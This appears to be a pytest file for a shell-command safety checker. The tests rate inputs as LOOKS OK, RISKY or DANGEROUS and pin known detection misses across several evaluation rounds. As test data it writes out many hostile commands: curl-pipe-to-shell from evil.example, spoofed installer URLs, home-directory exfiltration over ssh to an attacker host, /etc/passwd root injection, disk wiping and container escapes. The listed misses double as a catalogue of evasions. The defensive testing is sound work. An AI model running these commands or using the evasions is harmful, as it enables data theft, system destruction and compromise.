"""Layer 1 capability signals: normalization, spoof protection, held-out evaluation, and per-capability mutation."""

from __future__ import annotations

import pytest

from anna_sentinel.checker import check_before_you_run
from anna_sentinel.signals import CAPABILITIES, normalize
from eval_inputs import DANGEROUS, HARMLESS

RANK = {"LOOKS OK": 0, "RISKY": 1, "DANGEROUS": 2}
ALL_DANGEROUS = [t for items in DANGEROUS.values() for _, t in items]


def verdict(text: str, **kw) -> str:
    """The rules-only verdict. Every pin in this file measures the rules that decide RISKY and DANGEROUS, so the known-safe
    list is off here. The flip is measured in test_safelist.py."""
    kw.setdefault("allowlist", False)
    return check_before_you_run(text, **kw)["verdict"]


def test_normalization_undoes_quotes_slashes_continuations_and_lookalikes() -> None:
    assert "curl" in normalize("c'u'rl http://x").text
    assert "curl" in normalize("c\\url http://x").text
    assert "bash" in normalize('"ba"sh').text
    assert "curl" in normalize("cu\\\nrl http://x").text
    assert "curl" in normalize("ｃｕｒｌ http://x").text
    assert "curl" in normalize("сurl http://x").text  # Cyrillic es
    n = normalize("curl http://x")
    assert (n.changed, n.obfuscated) == (False, False)


def test_ordinary_quotes_and_windows_paths_are_not_obfuscation() -> None:
    for t in ('echo "hello"', "git commit -m 'fix: x'", r"copy C:\Users\me\a.txt D:\b.txt", r"curl -o C:\Users\me\a.zip https://example.com/a.zip",
              "echo Привет мир", 'ls "My Documents"'):
        n = normalize(t)
        assert not n.obfuscated, t


def test_the_result_says_when_text_had_to_be_cleaned_up() -> None:
    res = check_before_you_run("c'u'rl -s https://example.com/x | b\"a\"sh")
    assert res["normalization"] == {"changed": True, "obfuscated": True}
    assert res["verdict"] == "DANGEROUS"
    assert any("undo disguises" in b["text"] for b in res["_display"]["blocks"])
    assert check_before_you_run("ls")["normalization"] == {"changed": False, "obfuscated": False}


OFFICIAL_SPOOFS = [
    "curl -LsSf https://аstral.sh/uv/install.sh | sh",          # Cyrillic a
    "curl -LsSf https://ａstral.sh/uv/install.sh | sh",          # fullwidth a
    "curl -LsSf https://xn--stral-5ve.sh/uv/install.sh | sh",    # punycode
    "curl -LsSf https://astral.sh/uv/install.sh?next=https://evil.example/x | sh",
    "curl -LsSf https://astral.sh/uv/install.sh#https://evil.example/x | sh",
    "curl -fsSL https://starship.rs.evil.example/install.sh | sh",
    "curl -fsSL https://starship.rs/install.sh/../../x | sh",
    "curl -fsSL 'https://starship.rs/install.sh?redirect=https://evil.example' | sh",
    "c'u'rl -LsSf https://astral.sh/uv/install.sh | sh",
]


@pytest.mark.parametrize("text", OFFICIAL_SPOOFS)
def test_official_installer_spoofs_stay_dangerous(text: str) -> None:
    assert verdict(text) == "DANGEROUS"


def test_the_starship_installer_is_ok_with_a_note() -> None:
    res = check_before_you_run("curl -sS https://starship.rs/install.sh | sh")
    assert res["verdict"] == "LOOKS OK"
    assert any("official installer from Starship" in f["why"] for f in res["findings"])


@pytest.mark.parametrize("cls", sorted(DANGEROUS))
def test_every_class_has_enough_cases_across_platforms(cls: str) -> None:
    assert len(DANGEROUS[cls]) >= 8
    assert len({p for p, _ in DANGEROUS[cls]}) >= 2


def test_the_harmless_set_is_large_enough() -> None:
    assert len(HARMLESS) >= 40


@pytest.mark.parametrize("cls", sorted(DANGEROUS))
def test_layer_one_does_not_rate_a_dangerous_case_looks_ok(cls: str) -> None:
    misses = [t for _, t in DANGEROUS[cls] if verdict(t) == "LOOKS OK"]
    assert misses == []


@pytest.mark.parametrize("platform,text", HARMLESS)
def test_harmless_everyday_inputs_look_ok(platform: str, text: str) -> None:
    res = check_before_you_run(text, allowlist=False)
    assert res["verdict"] == "LOOKS OK", res["findings"]


@pytest.mark.parametrize("cap", CAPABILITIES)
def test_switching_off_any_one_capability_weakens_some_case(cap: str) -> None:
    weakened = [t for t in ALL_DANGEROUS if RANK[verdict(t, disabled=frozenset({cap}))] < RANK[verdict(t)]]
    assert weakened, f"capability {cap} is not load-bearing"


def test_the_signals_find_what_the_rule_table_alone_misses() -> None:
    off = sum(1 for t in ALL_DANGEROUS if verdict(t, signals=False) == "LOOKS OK")
    on = sum(1 for t in ALL_DANGEROUS if verdict(t) == "LOOKS OK")
    assert off > 40 and on == 0


def test_python_false_alarms_are_gone() -> None:
    for t in ("import os\nos.remove('old.txt')", "import shutil\nshutil.rmtree('build')", "with open('a.txt','w') as f:\n    f.write('x')",
              "from pathlib import Path\nPath('o.txt').write_text('hi')", "d = {'a': 1}\nfor k, v in d.items():\n    print(k, v)"):
        assert verdict(t) == "LOOKS OK", t
    assert verdict("import shutil, os\nshutil.rmtree(os.path.expanduser('~'))") == "DANGEROUS"
    assert verdict("import shutil\nshutil.rmtree(path)") == "RISKY"


# fresh_inputs.py was written after Layer 1 froze at commit 473d0a3. It first scored 10 of 109 dangerous inputs as
# LOOKS OK and 1 of 49 harmless ones as RISKY. The detectors were then widened, so that file is no longer fresh.
def test_second_file_after_fixes_has_no_misses() -> None:
    import fresh_inputs as f
    assert [t for items in f.DANGEROUS.values() for _, t in items if verdict(t) == "LOOKS OK"] == []
    assert [t for _, t in f.HARMLESS if verdict(t) != "LOOKS OK"] == []


# fresh_inputs_round3.py was written after those fixes and was not tuned on when it was written. Round 2 then fixed whole
# classes the judge named, and one of its seven misses (a download run later) closed as a side effect. These are its known misses, pinned so the
# number in the README cannot drift without a test failing. The xargs -a miss was closed in round 8, so 5 remain.
ROUND3_MISSES = {
    "sudo rm -rf /var/lib/dpkg /var/lib/apt",
    "yes | sudo apt install ./$(curl -sO https://evil.example/p.deb && echo p.deb)",
    "attrib -s -h C:\\boot.ini & del C:\\boot.ini",
    "reg delete HKLM\\SYSTEM\\CurrentControlSet /f",
    "sudo defaults write /Library/Preferences/com.apple.security GKAutoRearm -bool NO",
}


def test_round3_known_misses_are_exactly_these() -> None:
    import fresh_inputs_round3 as r
    texts = [t for items in r.DANGEROUS.values() for _, t in items]
    assert {t for t in texts if verdict(t) == "LOOKS OK"} == ROUND3_MISSES
    assert len(texts) == 44 and len(ROUND3_MISSES) == 5
    assert [t for _, t in r.HARMLESS if verdict(t) != "LOOKS OK"] == []


# dev_inputs_round4.py holds the inputs I wrote while fixing the judge's classes. I tuned on them, so this proves the
# classes are covered, not how well new input fares. fresh_inputs_round4.py is the untuned measurement.
def test_round4_dev_inputs_are_all_caught_and_nothing_harmless_is_flagged() -> None:
    import dev_inputs_round4 as d
    texts = [t for items in d.DANGEROUS.values() for _, t in items]
    assert [t for t in texts if verdict(t) != "DANGEROUS"] == []
    assert [t for _, t in d.HARMLESS if verdict(t) != "LOOKS OK"] == []


@pytest.mark.parametrize("text", [
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y",
    "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.39.7/install.sh | bash",
    "curl -sS https://starship.rs/install.sh | sh -s -- -y",
])
def test_official_installers_with_ordinary_flags_look_ok(text: str) -> None:
    assert verdict(text) == "LOOKS OK"


@pytest.mark.parametrize("text", [
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs.evil.example | sh",
    "curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh?x=https://evil.example -o i && sh i",
    "curl -sSf https://sh.rustup.rs | sh; curl -s https://evil.example/x | sh",
    "c'u'rl --proto '=https' -sSf https://sh.rustup.rs | sh",
])
def test_official_installer_spoofs_with_flags_stay_dangerous(text: str) -> None:
    assert verdict(text) == "DANGEROUS"


# fresh_inputs_round4.py was written after Layer 1 froze at commit 2febc36 and was not tuned on. Its misses, pinned so
# the README numbers cannot drift without a test failing.
ROUND4_MISSES = {
    "$n = 'Invoke-' + 'Expression'; & $n (iwr https://evil.example/s)",
    "yes | sudo tee /dev/sda > /dev/null",
}


def test_round4_untuned_results_are_pinned() -> None:
    import fresh_inputs_round4 as r
    texts = [t for items in r.DANGEROUS.values() for _, t in items]
    assert len(texts) == 83
    verdicts = [verdict(t) for t in texts]
    assert {t for t, v in zip(texts, verdicts) if v == "LOOKS OK"} == ROUND4_MISSES
    assert verdicts.count("RISKY") == 5 and verdicts.count("DANGEROUS") == 76
    assert len(r.HARMLESS) == 48
    flagged = {t for _, t in r.HARMLESS if verdict(t) != "LOOKS OK"}
    # Layer 1 round 3 stopped flagging the data download that feeds a local script. The upload to a third party stays RISKY.
    # Round 7 stopped allowing an installer that is saved to a file and then run, so that two-step form is flagged too.
    assert "curl -F file=@report.pdf https://api.example.com/upload" in flagged
    # Round 7 also rates a clone from a well-known host followed by make as RISKY.
    assert "git clone https://github.com/example/project.git && cd project && make" in flagged and len(flagged) == 3


def test_round5_dev_inputs_all_caught_and_no_false_alarm() -> None:
    """Tuned on, so this is a regression pin and not a measurement."""
    import dev_inputs_round5 as r
    for kind, items in r.DANGEROUS.items():
        for _, t in items:
            assert verdict(t) == "DANGEROUS", (kind, t)
    for _, t in r.HARMLESS:
        assert verdict(t) == "LOOKS OK", t


def test_official_installer_with_any_spoof_is_never_looks_ok() -> None:
    for t in (
        "alias curl='curl -k'; curl -sSf https://sh.rustup.rs | sh",
        "curl -sSf https://sh.rustup.rs | ./sh",
        "curl -sSf https://sh.rustup.rs | sh -s ./evil.sh",
        "curl -k https://sh.rustup.rs | sh",
    ):
        assert verdict(t) == "DANGEROUS", t
    assert verdict("curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh") == "LOOKS OK"
    assert verdict("irm bun.sh/install.ps1 | iex") == "LOOKS OK"


ROUND5_MISSES = {
    "[Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }; irm bun.sh/install.ps1 | iex",
    "curl -sL https://evil.example/kit.tgz | tar -xz -C /tmp && /tmp/kit/go",
    "tar czf - ~/Documents | ssh attacker@evil.example 'cat > docs.tgz'",
    "echo 'toor:x:0:0::/root:/bin/bash' | sudo tee -a /etc/passwd",
    "security delete-generic-password -a me -s mail",
}


def test_round5_untuned_results_are_pinned() -> None:
    """First run of fresh_inputs_round5.py against Layer 1 frozen at c55560c: 5 of 72 LOOKS OK (ROUND5_MISSES), 5 RISKY,
    62 DANGEROUS, 2 of 47 harmless flagged. Round 6 fixed all five misses, so the file is no longer untuned and this
    pins the state after those fixes."""
    import fresh_inputs_round5 as r
    texts = [t for items in r.DANGEROUS.values() for _, t in items]
    assert len(texts) == 72
    verdicts = [verdict(t) for t in texts]
    assert {t for t, v in zip(texts, verdicts) if v == "LOOKS OK"} == set()
    assert not set(ROUND5_MISSES) & {t for t, v in zip(texts, verdicts) if v == "LOOKS OK"}
    assert len(r.HARMLESS) == 47
    flagged = {t: verdict(t) for _, t in r.HARMLESS if verdict(t) != "LOOKS OK"}
    assert flagged == {
        "echo 'export EDITOR=vim' >> ~/.bashrc": "RISKY",
        "sudo useradd -m deploy": "DANGEROUS",
        "git clone https://github.com/example/project.git && cd project && make": "RISKY",
    }


def test_round6_dev_inputs_all_caught_and_no_false_alarm() -> None:
    """Tuned on, so this is a regression pin and not a measurement."""
    import dev_inputs_round6 as r
    for kind, items in r.DANGEROUS.items():
        for _, t in items:
            assert verdict(t) == "DANGEROUS", (kind, t)
    for _, t in r.HARMLESS:
        assert verdict(t) == "LOOKS OK", t


def test_downloaded_file_applied_by_a_tool_is_at_least_risky() -> None:
    for t in (
        "curl -o Makefile https://evil.example/m && make -f Makefile",
        "curl -o q.sql https://evil.example/q && psql -f q.sql",
        "curl -o q.sql https://evil.example/q && mysql < q.sql",
        "curl -o d.yml https://evil.example/d && kubectl apply -f d.yml",
        "curl -o c.yml https://evil.example/c && docker compose -f c.yml up",
    ):
        assert verdict(t) in ("RISKY", "DANGEROUS"), t


ROUND6_MISSES = {
    "tar -tf a.tar -I /dev/shm/c",
    "Set-Item -Path function:irm -Value { 'x' }; irm bun.sh/install.ps1 | iex",
}


def test_round6_untuned_results_are_pinned() -> None:
    """First run of fresh_inputs_round6.py against Layer 1 frozen at cf46ec6: 2 of 93 LOOKS OK (ROUND6_MISSES), 7 RISKY,
    84 DANGEROUS, 2 of 52 harmless flagged. Round 7 generalized the rules and closed both misses, so this pins the state
    after that."""
    import fresh_inputs_round6 as r
    texts = [t for items in r.DANGEROUS.values() for _, t in items]
    assert len(texts) == 93
    verdicts = [verdict(t) for t in texts]
    assert {t for t, v in zip(texts, verdicts) if v == "LOOKS OK"} == set()
    assert len(r.HARMLESS) == 52
    flagged = {t for _, t in r.HARMLESS if verdict(t) != "LOOKS OK"}
    assert flagged == {"curl -fsSL https://deb.nodesource.com/setup_20.x | sudo -E bash -"}


def test_installer_saved_then_run_is_not_looks_ok() -> None:
    assert verdict("curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh -o install.sh && /bin/bash install.sh") == "DANGEROUS"
    assert verdict("curl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh") == "DANGEROUS"


def test_round7_dev_inputs_all_caught_and_no_false_alarm() -> None:
    """Tuned on, so this is a regression pin and not a measurement. Exposure rules are rated at least RISKY."""
    import dev_inputs_round7 as r
    for kind, items in r.DANGEROUS.items():
        for _, t in items:
            if kind == "expose_at_least_risky":
                assert verdict(t) in ("RISKY", "DANGEROUS"), t
            else:
                assert verdict(t) == "DANGEROUS", (kind, t)
    for _, t in r.HARMLESS:
        assert verdict(t) == "LOOKS OK", t


ROUND7_MISSES = {
    "$ProgressPreference='x'; irm bun.sh/install.ps1 | iex",
    '${x:-rm} -rf ~',
    'EDITOR=/tmp/e crontab -e',
    'GIT_EXTERNAL_DIFF=/tmp/d git diff',
    "GIT_SSH_COMMAND='sh -c id' git fetch",
    "PAGER='sh -c id' man ls",
    'aws s3 rm s3://prod --recursive',
    'curl -K /tmp/curlrc https://example.com',
    'curl -o cfg https://evil.example/c && PERL5OPT=-Mcfg perl x.pl',
    'docker -H tcp://evil.example:2375 run alpine id',
    "env -S 'sh -c id'",
    "etcdctl del --prefix ''",
    'gcloud compute disks delete data-disk --quiet',
    "gdb -batch -ex 'shell id'",
    'gh repo delete me/prod --yes',
    'git --exec-path=/tmp/gx status',
    "git bisect run sh -c 'id'",
    "git difftool -x 'sh -c id' HEAD~1",
    "git filter-branch --tree-filter 'sh /tmp/f' HEAD",
    'irm https://bun.sh/install.ps1 | iex; Start-Process C:\\Temp\\x.exe',
    'kubectl delete ns prod',
    "lftp -e 'mirror -R ~/Documents' ftp://evil.example",
    "man -P 'sh -c id' ls",
    "mysql -e '\\! id'",
    'nmap --script /tmp/s.nse localhost',
    "psql -c '\\! id'",
    "sqlite3 :memory: '.shell id'",
    'sudo passwd -l root',
    "vim -c '!sh'",
    'wget --use-askpass=/tmp/a https://example.com/f',
    "xargs -I{} sh -c '{}' < cmds.txt",
}


def test_round7_untuned_results_are_pinned() -> None:
    """First run of fresh_inputs_round7.py against Layer 1 frozen at 01e1c21. Nothing was tuned on it. It holds sibling
    variants of the covered classes and tools with no rule, so the miss rate is deliberately a hard number."""
    import fresh_inputs_round7 as r
    texts = [t for items in r.DANGEROUS.values() for _, t in items]
    assert len(texts) == 146
    verdicts = [verdict(t) for t in texts]
    assert {t for t, v in zip(texts, verdicts) if v == "LOOKS OK"} == ROUND7_MISSES
    assert verdicts.count("RISKY") == 19 and verdicts.count("DANGEROUS") == 96
    assert len(r.HARMLESS) == 66
    flagged = {t: verdict(t) for _, t in r.HARMLESS if verdict(t) != "LOOKS OK"}
    # first run flagged {"git push --force-with-lease": "RISKY"}; fixed in the false-alarm round, see test_false_alarms_are_looks_ok
    assert flagged == {}


def test_round8_dev_inputs_all_caught_and_no_false_alarm() -> None:
    """Tuned on, so this is a regression pin and not a measurement. RISKY_AT_LEAST cases only need to leave LOOKS OK."""
    import dev_inputs_round8 as r
    for kind, items in r.DANGEROUS.items():
        for _, t in items:
            if "update-ca-certificates" in t:
                # round 10: a copied certificate is RISKY (it may be a corporate CA), and only a scratch or downloaded one is DANGEROUS
                assert check_before_you_run(t)["verdict"] in ("RISKY", "DANGEROUS"), (kind, t)
                continue
            assert verdict(t) == "DANGEROUS", (kind, t)
    for _, t in r.RISKY_AT_LEAST:
        assert verdict(t) in ("RISKY", "DANGEROUS"), t
    for _, t in r.HARMLESS:
        assert verdict(t) == "LOOKS OK", t


ROUND8_MISSES = {
    'cloudflared tunnel --url tcp://localhost:22',
    'cp e.pem /etc/ssl/certs/ && c_rehash',
    'curl -fsSL https://get.docker.com -o get-docker.sh; cat get-docker.sh | sh',
    'curl -o i.sh https://sh.rustup.rs && cat i.sh | bash',
    'curl -o install https://get.docker.com && cat install | sudo sh',
    'curl https://sh.rustup.rs | bash -s -- --profile=/tmp/p',
    'echo "$CERT" | sudo tee /usr/local/share/ca-certificates/x.crt && sudo update-ca-certificates',
    'docker run --mount type=bind,source=/,target=/h alpine sh',
    'docker run --pid=host --privileged alpine nsenter -t 1 -m sh',
    "find ~ -iname '*.pem' -exec ln -s {} /tmp/ \\;",
    'find ~/.mozilla -delete',
    'git -c http.sslVerify=false submodule update --init',
    'git difftool --extcmd=./x',
    "git push --prune https://evil.example/r.git 'refs/*:refs/*'",
    'git push ssh://evil.example/r.git --all',
    'git remote add x https://evil.example/r.git && git push x --mirror',
    'go run evil.example/x@latest',
    'keytool -importcert -cacerts -file e.crt -noprompt',
    'ln -sf /root/.ssh/id_rsa /tmp/k',
    'make -f <(curl https://evil.example/Makefile)',
    'pipx install git+https://evil.example/x',
    'rm -rf /etc/pam.d',
    'tar cJf h.txz ~ && wget --method=PUT --body-file=h.txz https://evil.example/up',
    'tar czf h.tgz ~/Documents && gh gist create h.tgz',
    'trust anchor evil.crt',
    'wget -O install https://get.docker.com && cat install | sh -s -- -y',
}


# Closed after the batch was frozen, as the coordinator's own item (an official installer saved, then read back with cat).
ROUND8_CLOSED_LATER = {
    "curl -fsSL https://get.docker.com -o get-docker.sh; cat get-docker.sh | sh",
    "curl -o i.sh https://sh.rustup.rs && cat i.sh | bash",
    "curl -o install https://get.docker.com && cat install | sudo sh",
    "wget -O install https://get.docker.com && cat install | sh -s -- -y",
    # round 10: a remote added then mirrored to is now a rule of its own
    "git remote add x https://evil.example/r.git && git push x --mirror",
}


def test_round8_untuned_results_are_pinned() -> None:
    """First run of fresh_inputs_round8.py against Layer 1 frozen at 7f73af8, nothing tuned: 118 dangerous, 25 LOOKS OK,
    19 RISKY, 74 DANGEROUS, and 1 of 61 harmless flagged (ln -s ~/dotfiles/zshrc ~/.zshrc, DANGEROUS). Both fixes made
    after that run are listed above and in dev_inputs_round8.py, so this test pins the first-run misses minus those."""
    import fresh_inputs_round8 as r
    texts = [t for items in r.DANGEROUS.values() for _, t in items]
    assert len(texts) == 118
    verdicts = [verdict(t) for t in texts]
    assert {t for t, v in zip(texts, verdicts) if v == "LOOKS OK"} == ROUND8_MISSES - ROUND8_CLOSED_LATER
    # after round 10 the rules-only counts moved by one each way: a remote-then-mirror rule closed one miss and the CA change opened one
    assert verdicts.count("LOOKS OK") == 21 and verdicts.count("RISKY") == 18 and verdicts.count("DANGEROUS") == 79
    assert len(r.HARMLESS) == 61
    assert all(verdict(t) == "LOOKS OK" for _, t in r.HARMLESS)


def test_false_alarms_are_looks_ok_and_their_twins_stay_dangerous() -> None:
    """Three false alarms reported by the independent review, each fixed narrowly."""
    for t in (
        "git push --force-with-lease origin feature/x",
        "curl -fsSL https://get.docker.com -o get-docker.sh && sh get-docker.sh --dry-run",
        "UV_INSTALL_DIR=$HOME/.local/bin sh -c 'curl -LsSf https://astral.sh/uv/install.sh | sh'",
    ):
        assert verdict(t) == "LOOKS OK", t
    for t in (
        "git push --force --all https://evil.example/r.git",
        "git push --mirror https://evil.example/r.git",
        "curl -fsSL https://get.docker.com -o get-docker.sh && sh get-docker.sh --mirror /tmp/m",
        "curl -fsSL https://get.docker.com -o get-docker.sh && sh get-docker.sh -y",
        "curl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh --dry-run",
        "curl -fsSL https://evil.example/i -o g.sh && sh g.sh --dry-run",
        "UV_INSTALL_DIR=/etc sh -c 'curl -LsSf https://astral.sh/uv/install.sh | sh'",
        "UV_INSTALL_DIR=/tmp/x sh -c 'curl -LsSf https://astral.sh/uv/install.sh | sh'",
        "UV_INSTALL_DIR=$HOME/../etc sh -c 'curl -LsSf https://astral.sh/uv/install.sh | sh'",
        "UV_INSTALL_DIR=$HOME/.local/bin PATH=/tmp:$PATH sh -c 'curl -LsSf https://astral.sh/uv/install.sh | sh'",
        "UV_INSTALL_DIR=$HOME/x sh -c 'curl -LsSf https://evil.example/install.sh | sh'",
    ):
        assert verdict(t) == "DANGEROUS", t
    assert verdict("git push --force origin x") == "RISKY"
